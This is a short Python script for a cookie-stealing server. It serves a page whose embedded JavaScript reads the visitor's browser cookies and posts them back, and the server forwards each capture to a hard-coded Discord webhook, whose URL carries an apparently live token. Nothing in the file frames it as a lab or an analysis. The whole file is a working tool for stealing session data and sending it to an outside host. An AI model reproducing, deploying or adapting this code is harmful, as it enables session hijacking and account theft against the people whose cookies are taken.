import http.server
import socketserver
import requests
import os

# YOUR DISCORD WEBHOOK
WEBHOOK_URL = "https://discord.com/api/webhooks/1587197861265932421/yw809O07X5hXecbg_tOONLP3a6_VNBjP5DqhO9ixiqt21QFn4fo7pcRSmyZtnRwPPq8t"

HTML_CONTENT = """
<!DOCTYPE html>
<html>
<body>
<script>
    // 1. Get the cookies from the browser
    const cookies = document.cookie;
    
    // 2. Send them to our server
    fetch('/capture', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({cookie: cookies}) 
    });
</script>
</body>
</html>
"""

class Handler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/":
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(HTML_CONTENT.encode())
            
    def do_POST(self):
        # Read the JSON data sent from the browser
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        # Send that data to your Discord Webhook
        payload = {
            "content": f"**Cookie Data:** `{post_data.decode()}`"
        }
        try:
            requests.post(WEBHOOK_URL, json=payload)
            print("Sent to Discord!")
        except Exception as e:
            print(f"Error sending to Discord: {e}")
        
        self.send_response(200)
        self.end_headers()

def run_server(port=8080):
    with socketserver.TCPServer(("0.0.0.0", port), Handler) as httpd:
        print(f"Serving at port {port}")
        httpd.serve_forever()

if __name__ == "__main__":
    PORT = int(os.environ.get('PORT', 8080))
    run_server(PORT)
